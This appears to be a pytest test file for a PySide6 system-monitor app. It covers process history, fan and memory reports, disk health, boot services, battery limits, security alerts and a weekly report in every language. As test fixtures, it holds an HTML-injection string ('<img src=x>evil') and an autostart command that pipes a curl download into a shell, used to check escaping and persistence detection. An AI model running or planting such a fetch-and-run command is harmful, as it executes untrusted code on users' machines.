"""The newer windows: memory, fan, who kept it busy, power, disks, start, watch, week"""
import os
import sys
import time

import pytest

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtCore import QEvent, QPointF, Qt
from PySide6.QtGui import QMouseEvent

from sysnet import block, boot, cpulimit, diskhealth, logins, persist, weekwindow
from sysnet.i18n import LANGUAGES, T
from sysnet.machinepages import StartPage
from sysnet.sysinfo import Disk, Look, Process
from test_app import A, make
from test_cpulimit import LINUX, machine, settle

EVIL = "<img src=x>evil"


def busy(w, hours=3):
    """Some hours of records"""
    clock = [time.time() - hours * 3600]
    for log in w.records:
        log._clock = lambda: clock[0]
    while clock[0] < time.time() - 30:
        clock[0] += 30
        late = clock[0] > time.time() - 1800
        w.heat_log.add(88 if late else 60)
        w.load_log.add(95 if late else 10)
        w.memory_log.add(93 if late else 40)
        w.fan_log.add(5200 if late else 0)
        w.program_log.add([Process(1, EVIL if late else "brave", "cy", 80 if late else 4, 3e9), Process(2, "brave", "cy", 1, 1e9), Process(3, "idle", "cy", 0, 5e9)])


def test_programs_behind_every_point(tmp_path):
    w = make(tmp_path)
    busy(w)
    now = time.time()
    names = [n for n, _, _ in w.program_log.report(now - 900, now)]
    assert names[0] == EVIL and set(names) == {EVIL, "brave", "idle"}
    assert w.program_log.report(now - 9000, now - 7200)[0][0] == "brave" and w.program_log.report(0, 1) == []
    w.save_records()
    again = A.proclog.ProgramLog(tmp_path)
    assert again.report(now - 9e4, now)[0][0] == EVIL
    w.show_system()
    s = w._system_window
    s.tabs.setCurrentIndex(1)
    r = s.report
    r.resize(960, 460)
    r.grab()
    last = r.chart.parts[-2]
    at = QPointF(r.chart.x(last.start + 300), 40)
    A.QApplication.sendEvent(r.chart, QMouseEvent(QEvent.Type.MouseButtonPress, at, at, Qt.MouseButton.LeftButton, Qt.MouseButton.LeftButton, Qt.KeyboardModifier.NoModifier))
    assert r.moment == (last.start, last.start + 600) and r.top.rows[0][0] == EVIL and r.top.single
    assert EVIL in r.text()
    r.grab()
    r.top.all.click()
    assert r.moment is None and not r.top.single
    again.clear()
    assert again.report(0, now) == []


def test_busy_slots_stay_small(tmp_path):
    now = [1_800_000_000.0]
    log = A.proclog.ProgramLog(tmp_path, lambda: now[0])
    for _ in range(50):
        now[0] += 30
        log.add([Process(i, f"p{i}", "", i / 10, 1e6 * i) for i in range(200)])
    log.save()
    assert min(len(p) for _, p in log.data.values()) <= 24
    now[0] += 100 * 86400
    log.add([])
    now[0] += 30
    log.add([])
    log.save()
    assert len(list((tmp_path / "busy").glob("*.json"))) == 1       # the old day is gone
    (tmp_path / "busy/2027-01-02.json").write_text('{"5": [1, {"a": "x"}]}')
    assert log.report(0, 2e9) == []


def test_all_pages_in_every_language(tmp_path, monkeypatch):
    monkeypatch.setattr(diskhealth, "drives", lambda: [diskhealth.Drive(EVIL, 5 * 10**11, "nvme", "bad", 41, 900, 97, 3, 2)])
    monkeypatch.setattr(boot, "look", lambda: {"times": {"kernel": 1.0, "userspace": 70.0, "total": 71.0}, "units": {"cups.service": True, "ModemManager.service": False},
                                               "blame": [("NetworkManager-wait-online.service", 61.0), ("cups.service", 0.4)]})
    monkeypatch.setattr(boot, "programs", lambda: [{"id": "a.desktop", "name": EVIL, "does": "x", "on": True}])
    w = make(tmp_path)
    busy(w)
    w.set_system(Look(10, [10.0] * 4, 90.0, [90.0] * 4, 2.0, fan=0.0, disks=[Disk("/", 1000, 900, 100)]))
    try:
        for code in LANGUAGES:
            w.set_language(code)
            w.show_system()
            s = w._system_window
            for i in range(s.tabs.count()):
                s.tabs.setCurrentIndex(i)
                wait(s)
                s.grab()
            assert s.fan_report.verdict.text() == T["fan_stuck"] and T["fan_still"] in s.fan_report.facts.text()
            assert s.memory_report.top.rows[0][0] == "idle" and s.memory_report.verdict.text() in (T["ram_full"], T["ram_tight"])
            assert s.disk_page.head.text() == T["k_alarm"] and s.disk_page.table.item(0, 0).text() == EVIL
            assert T["s_initrd"] not in s.start_page.head.text() and s.start_page.table.rowCount() == 3
            assert s.start_page.table.item(0, 2).text() == T["u_NetworkManager-wait-online"]
    finally:
        T.set("en")


def wait(s):
    end = time.time() + 5
    while (s.disk_page.busy or s.start_page.busy) and time.time() < end:
        A.QApplication.processEvents()
        time.sleep(0.005)


@LINUX
def test_automatic_on_the_page(tmp_path, monkeypatch):
    base, _ = machine(tmp_path, monkeypatch)
    battery = tmp_path / "sys/class/power_supply/BAT0"
    battery.mkdir(parents=True)
    (battery / "charge_control_end_threshold").write_text("100")
    w = make(tmp_path)
    w.show_system(page=5)
    p = w._system_window.limit_page
    monkeypatch.setattr(block, "ask_root", lambda *a: block.command(list(a)) or (True, ""))
    assert p.several.isHidden()
    p.automatic.setChecked(True)
    assert p.single.isHidden() and p.apply.isEnabled()
    p.fields["battery"].choose(65)
    p.apply.click()
    settle(w, p)
    assert block.read_options()["auto"] == {"battery": 65, "plugged": 100, "hot": 60} and not p.apply.isEnabled() and p.off.isEnabled()
    assert T.percent(65) in p.state.text() and p.automatic.isChecked()
    p.charge.setCurrentIndex(2)
    p.charge_apply.click()
    settle(w, p)
    assert block.read_options()["charge"] == 80 and p.charge_state.text() == T["p_care_on"].format(n=T.percent(80)) and block.read_options()["auto"]
    p.off.click()
    settle(w, p)
    assert block.read_options()["auto"] is None and not p.automatic.isChecked() and cpulimit.now() == 100
    p.charge.setCurrentIndex(4)
    p.charge_apply.click()
    settle(w, p)
    assert block.charge_now() == 100 and not block.options_file().exists()


@LINUX
def test_switching_a_service_off(tmp_path, monkeypatch):
    machine(tmp_path, monkeypatch)
    on, asked = {"cups.service": True}, []
    monkeypatch.setattr(boot, "look", lambda: {"times": {}, "units": dict(on), "blame": [("dbus.service", 1.0)]})
    monkeypatch.setattr(boot, "programs", lambda: [])

    def root(*a):
        asked.append(a)
        on["cups.service"] = a[1] == "on"
        return True, ""
    monkeypatch.setattr(block, "ask_root", root)
    monkeypatch.setattr(A.QMessageBox, "question", lambda *a, **k: A.QMessageBox.StandardButton.Yes)
    w = make(tmp_path)
    page = StartPage(w)

    def finished():
        end = time.time() + 5
        while (page.waiting or page.busy) and time.time() < end:
            A.QApplication.processEvents()
            time.sleep(0.005)
    page.fill()
    finished()
    page.table.selectRow(0)
    assert page.chosen() == "dbus.service" and not page.switch.isEnabled()          # that one is needed
    page.table.selectRow(1)
    page.switch.click()
    finished()
    page.table.selectRow(1)
    assert asked == [("boot", "off", "cups.service")] and page.switch.text() == T["s_turn_on"]
    page.switch.click()
    finished()
    assert asked[-1] == ("boot", "on", "cups.service")


def test_watch_window_and_alerts(tmp_path, monkeypatch):
    w, told = make(tmp_path), []
    monkeypatch.setattr(w, "alert", lambda title, text, report="": told.append((title, text, report)))
    g = w.watch
    g.take_starts({"cron|old": persist.entry("cron", "old", "/usr/bin/old", "/etc/crontab")})
    new = persist.entry("autostart", EVIL, "sh -c 'curl x | sh'", "/home/x/a.desktop")
    w.set_found("starts", g.take_starts({"autostart|evil": new}))
    g.take_usb({})
    w.set_found("usb", g.take_usb({"1:2:": {"name": EVIL, "id": "1:2", "serial": "", "kinds": ["keyboard"]}}))
    w.set_found("eyes", g.take_eyes({("camera", EVIL)}))
    g.known.data["logins"] = 1.0
    now = time.time()
    w.set_found("logins", g.take_logins([logins.Login(now - i, False, "sudo", EVIL) for i in range(6)]))
    w.set_found("logins", g.take_logins([logins.Login(now + 1, True, "ssh", "cy", "203.0.113.9")]))
    w.set_found("disk", [diskhealth.Drive("X", state="bad")])
    w.set_found("disk", [diskhealth.Drive("X", state="bad")])
    assert [r for _, _, r in told] == ["starts", "usb", "eyes", "logins", "logins", "disks"]
    for name in ("starts", "usb", "eyes", "logins"):
        w.set_tell(name, False)
    w.set_found("usb", [{"name": "x", "kinds": []}])
    assert len(told) == 6
    try:
        for code in LANGUAGES:
            w.set_language(code)
            for _, _, where in told:
                w.open_from_alert(where)
            x = w._watch_window
            for i in range(4):
                x.tabs.setCurrentIndex(i)
                x.grab()
            x.tabs.setCurrentIndex(0)
            assert x.now.rowCount() == 1 and x.now.item(0, 0).text() in (T["w_new"], T["w_odd"]) and x.now.item(0, 5).text() == "T1547.013"
            assert x.eyes.item(0, 3).text() == T["w_running"] and x.usb.item(0, 3).text()
            x.view.setCurrentIndex(1)
            assert x.past.rowCount() == 2
            x.search.setText("nothing like this")
            assert x.past.rowCount() == 0
        x.search.setText("")
        x.view.setCurrentIndex(0)
        x.now.selectRow(0)
        x.accept.click()
        assert not any(e.get("new") for _, e in g.starts())
        monkeypatch.setattr(A.QMessageBox, "question", lambda *a, **k: A.QMessageBox.StandardButton.Yes)
        x.tabs.setCurrentIndex(2)
        x.forget("usb")
        assert x.usb.rowCount() == 0 and g.known.data["usb"]
    finally:
        T.set("en")


def test_week(tmp_path, monkeypatch):
    w = make(tmp_path)
    w.show_week()                                                # nothing recorded yet
    busy(w)
    w.drives = [diskhealth.Drive(EVIL, state="wear")]
    w.watch.take_starts({})
    w.watch.take_starts({"a": persist.entry("autostart", EVIL, "x", "/home/a")})
    try:
        for code in LANGUAGES:
            w.set_language(code)
            w.show_week()
            x = w._week_window
            x.grab()
            text, page = weekwindow.as_text(x.data), weekwindow.as_html(x.data, True)
            assert EVIL in text and "<img" not in page and "&lt;img" in page and "Content-Security-Policy" in page
            assert T["y_line"].split("{")[0] in text
    finally:
        T.set("en")
    assert not w.week_due()                                      # the first week only begins
    w.cfg.setValue("week_told", "2020-1")
    assert w.week_due() and not w.week_due()
